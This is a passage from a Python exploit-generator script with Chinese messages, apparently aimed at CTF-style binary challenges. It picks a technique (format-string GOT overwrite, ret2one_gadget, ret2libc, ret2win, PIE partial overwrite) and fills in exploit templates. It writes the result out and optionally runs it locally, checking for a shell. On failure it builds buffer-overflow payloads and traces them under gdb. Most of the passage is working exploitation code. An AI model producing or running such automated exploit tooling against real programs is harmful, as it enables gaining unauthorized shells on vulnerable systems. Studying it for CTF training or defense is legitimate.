            sys.exit("[-] 二进制里没有 system，无法把 GOT 改成 system")
        code = FMTSTR_TEMPLATE.format(
            fmt_offset=0, target_sym=args.fmt_target_sym,
            write_size=args.write_size, numbwritten=args.numbwritten, **common
        )
    elif mode == "ret2one_gadget":
        if elf.bits != 64:
            sys.exit("[-] ret2one_gadget 目前只支持 64 位")
        if "puts" not in (elf.plt or {}) or "puts" not in (elf.got or {}):
            sys.exit("[-] ret2one_gadget 需要 puts@plt/got 做泄漏")
        if shutil.which("one_gadget") is None:
            print("[-] 未安装 one_gadget：gem install one_gadget 后再试")
            sys.exit(2)
        ret_sym = args.return_sym or "main"
        if ret_sym not in elf.symbols:
            sys.exit(f"[-] 找不到 {ret_sym} 符号，无法做二次利用")
        if args.libc and args.libc != "auto":
            libc_path = os.path.abspath(args.libc)
            offsets, cons = one_gadget_candidates(libc_path)
            if not offsets:
                print(f"[-] one_gadget 在 {libc_path} 里没找到可用偏移")
                sys.exit(2)
            print(f"[*] one_gadget 候选: {[hex(x) for x in offsets]}")
            for off in offsets:
                print(f"[*]   {hex(off)} 约束: {cons.get(off) or '-'}")
            cands = [(libc_path, offsets, cons)]
        else:
            paths = find_libcs(elf, args.binary)
            if not paths:
                sys.exit("[-] 本地没有匹配架构的 libc；请用 --libc 指定")
            print(f"[*] 本地 libc 候选: {paths}")
            cands = []
            for p in paths:
                offsets, cons = one_gadget_candidates(p)
                if offsets:
                    cands.append((p, offsets, cons))
                    print(f"[*] one_gadget {p}: {[hex(x) for x in offsets]}")
            if not cands:
                print("[-] 所有本地 libc 候选都没跑出 one_gadget 偏移")
                sys.exit(2)
        code = RET2ONE_GADGET_TEMPLATE.format(
            main=ret_sym, og_candidates=cands,
            loader=args.loader, libdir=args.libdir, **common
        )
    else:
        ret_sym = args.return_sym or "main"
        if ret_sym not in elf.symbols:
            sys.exit(f"[-] 找不到 {ret_sym} 符号，无法做二次利用")
        if args.libc and args.libc != "auto":
            if elf.bits == 32:
                leak_sym, leak_args = pick_leak32(elf)
                print(f"[*] i386 ret2libc: 泄漏符号={leak_sym} args={leak_args}")
                code = RET2LIBC32_TEMPLATE.format(
                    libc_rel=os.path.abspath(args.libc), main=ret_sym,
                    leak_sym=leak_sym, leak_args=leak_args,
                    loader=args.loader, libdir=args.libdir, **common
                )
            else:
                ogs = [] if args.no_one_gadget else one_gadget_offsets(args.libc)
                if ogs:
                    print(f"[*] one_gadget 候选: {[hex(x) for x in ogs]}")
                code = RET2LIBC_TEMPLATE.format(
                    libc_rel=os.path.abspath(args.libc), main=ret_sym,
                    one_gadgets=ogs, loader=args.loader, libdir=args.libdir, **common
                )
        else:
            paths = find_libcs(elf, args.binary)
            if not paths:
                sys.exit("[-] 本地没有匹配架构的 libc；请用 --libc 指定")
            print(f"[*] 本地 libc 候选: {paths}")
            code = RET2LIBC_AUTO_TEMPLATE.format(
                libc_paths=paths, main=ret_sym, **common
            )

    # 生成的脚本也禁 core，避免测试崩溃刷满磁盘
    code = code.replace(
        "#!/usr/bin/env python3\n",
        "#!/usr/bin/env python3\n"
        "import resource\n"
        "try:\n    resource.setrlimit(resource.RLIMIT_CORE, (0, 0))\n"
        "except Exception:\n    pass\n",
        1,
    )
    with open(out, "w") as f:
        f.write(code)
    os.chmod(out, 0o755)
    print(f"[+] 已生成: {out}  (mode={mode})")
    # 不带 --run 时不写"进入本地验证"，免得误导（NIT-1）
    stage(4, "primitive", "脚本已生成" + ("，进入本地验证（CHECK）" if args.run else ""))

    if args.run:
        ok, text = run_check(out, args.binary)
        print(text.strip())
        if ok:
            stage(5, "target", "本地 PASS：命中成功判据（shell marker 或 SUCCESS）")
        else:
            stage(5, "target", "本地未通过，开始取证")
            if mode in ("ret2win", "pie-partial"):
                win = elf.sym[symbol] + sym_off
                try:
                    ret = ROP(elf).find_gadget(["ret"])[0]
                except Exception:
                    ret = None
                payloads = {}
                if mode == "pie-partial":
                    payloads = {d: b"A" * padding + p16((win + d) & 0xffff)
                                for d in (0, 8, 4, 12)}
                else:
                    payloads = {a: b"A" * padding + (p64(ret) * a if ret else b"") + p64(win)
                                for a in (0, 1, 2)}
                for a, p in payloads.items():
                    reason, rip = diagnose(args.binary, p, elf, expected=win)
                    if mode == "pie-partial" and rip and (rip & 0xfff) in {
                            (win + d) & 0xfff for d in range(17)}:
                        reason = "target-reached"
                    print(f"[DIAG] {'delta' if mode == 'pie-partial' else 'align'}={a} "
                          f"reason={reason} rip={hex(rip) if rip else None}")
                    print(f"[HINT] {suggestion(reason)}")
                    if reason == "target-reached":
                        break
            else:
                # 通用取证：没有模式专属 payload 时，用 padding 填充 + 目标地址
                #（fmt 类模式没有 padding 时用循环模式）跑一次 gdb 归因
                try:
                    win = elf.sym[symbol] + sym_off if symbol else None
                except Exception:
                    win = None
                if padding is not None:
                    p = b"A" * padding + (p64(win) if win and elf.bits == 64
                                          else win.to_bytes(4, "little") if win else b"")
                else:
                    p = cyclic(512, n=elf.bytes)
                reason, rip = diagnose(args.binary, p, elf, expected=win)
                print(f"[DIAG] align=0 reason={reason} rip={hex(rip) if rip else None}")
                print(f"[HINT] {suggestion(reason)}")
            sys.exit(0 if ok else 1)


if __name__ == "__main__":
    main()
